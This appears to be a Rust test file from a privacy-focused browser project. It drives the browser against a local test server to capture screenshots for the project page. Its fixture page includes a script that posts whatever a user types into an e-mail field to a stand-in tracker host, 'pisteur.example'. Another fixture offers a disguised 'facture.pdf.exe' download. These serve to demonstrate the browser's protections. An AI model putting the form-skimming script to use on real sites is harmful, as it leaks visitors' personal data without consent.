//! Real pictures of the program for the page that presents the project. They prove nothing, and are only made when asked for:
//! `BRUME_PICTURES` names their folder.

use std::{env, fs, net::TcpListener, path::Path, thread, time::Duration};

use serde_json::json;

use crate::{
    harness::{Browser, profile::Profile, wait_until},
    sealed::type_in,
    server::{Answer::*, Site},
};

/// The names ending with `.example` must be this computer: scripts/ci/windows.ps1 says it to the machine of GitHub.
const OPTIONS: [&str; 2] = ["--scale", "2"];
/// The port that an address does not show. Windows may keep it: the pictures then show another one.
const PORT: u16 = 80;

const ACCOUNT: &str = "<!doctype html><meta charset=utf-8><title>TITLE</title><style>
body { font: 17px system-ui; margin: 0; padding: 34px 0; background: #fff; color: #0a0b12; }
main { width: 320px; margin: auto; } h1 { font-size: 28px; margin: 0 0 20px; } label { font-size: 14px; }
input { box-sizing: border-box; width: 100%; font: inherit; padding: 9px; margin: 6px 0 14px; border: 2px solid #1f3df0; }
button { width: 100%; font: inherit; padding: 10px; border: 0; background: #0a0b12; color: #fff; }
</style><main><h1>TITLE</h1><label>E-mail<input id=field type=email></label><button>SEND</button></main><script>
field.oninput = () => field.value.length > 9 && fetch('http://pisteur.example:' + (location.port || 80), { method: 'POST', mode: 'no-cors', body: field.value });
</script>";

const INVOICE: &str = "<!doctype html><title>Facture</title><style>body { background: #fff }</style><a id=file href='/facture.pdf.exe'>x</a>";

fn save(browser: &Browser, folder: &Path, name: &str) {
    // The end of what moves in the interface.
    thread::sleep(Duration::from_secs(2));
    fs::write(folder.join(format!("{name}.bmp")), browser.picture()).unwrap();
}

#[test]
#[ignore = "only makes pictures"]
fn the_program_as_it_is() {
    let folder = env::var_os("BRUME_PICTURES").expect("the folder of the pictures");
    let folder = Path::new(&folder);
    fs::create_dir_all(folder).unwrap();
    for (language, title, send) in [
        ("french", "Crée ton compte", "Envoyer"),
        ("english", "Create your account", "Send"),
    ] {
        let account = ACCOUNT.replace("TITLE", title).replace("SEND", send);
        let is_free = TcpListener::bind(("127.0.0.1", PORT)).is_ok();
        let site = Site::start_at(
            if is_free { PORT } else { 0 },
            &[
                ("/compte", Page(account.leak())),
                ("/facture", Page(INVOICE)),
                ("/facture.pdf.exe", File),
            ],
        );
        let sites = ["boutique.example", "facture.example", "pisteur.example"];
        let settings = json!({ "language": language, "theme": "light", "httpSites": sites });
        let profile = Profile::new("", settings);
        let browser = profile.start_with(&OPTIONS);

        let url = |host: &str, path: &str| match site.address().port() {
            PORT => format!("http://{host}{path}"),
            port => format!("http://{host}:{port}{path}"),
        };
        let view = browser.open(&url("boutique.example", "/compte"));
        type_in(&view, "#field", "lea@exemple.fr");
        browser.until("S.page.sealed.length");
        save(&browser, folder, &format!("{language}-sealed"));

        browser
            .open(&url("facture.example", "/facture"))
            .click("#file");
        browser.until("S.downloads[0]?.inspection?.state === 'done'");
        save(&browser, folder, &format!("{language}-file"));
        browser.run("downloads");
        save(&browser, folder, &format!("{language}-file-again"));
        browser.send(
            "download",
            json!({ "id": browser.get("S.downloads[0].id"), "action": "delete" }),
        );

        // The real lists, from the sites that make them.
        browser.send("update-filters", json!(null));
        wait_until("the filter lists", || {
            browser.get("S.blocker.filters > 1000 && !S.blocker.updating") == json!(true)
        });
        browser.run("settings");
        browser
            .interface()
            .until("document.getElementById('section-privacy')");
        browser
            .interface()
            .eval("document.getElementById('section-privacy').scrollIntoView()");
        save(&browser, folder, &format!("{language}-privacy"));
        browser.interface().eval(
            "[...document.querySelectorAll('.option-text span')]
               .find((one) => ['Effacement à la fermeture', 'Clear on exit'].includes(one.textContent))
               .scrollIntoView({ block: 'center' })",
        );
        save(&browser, folder, &format!("{language}-erased"));
        println!("filters: {}", browser.get("S.blocker.filters"));
        drop(site);
        // Nothing is left to prove, and the window may ask to stay or not.
        browser.kill();
    }
}
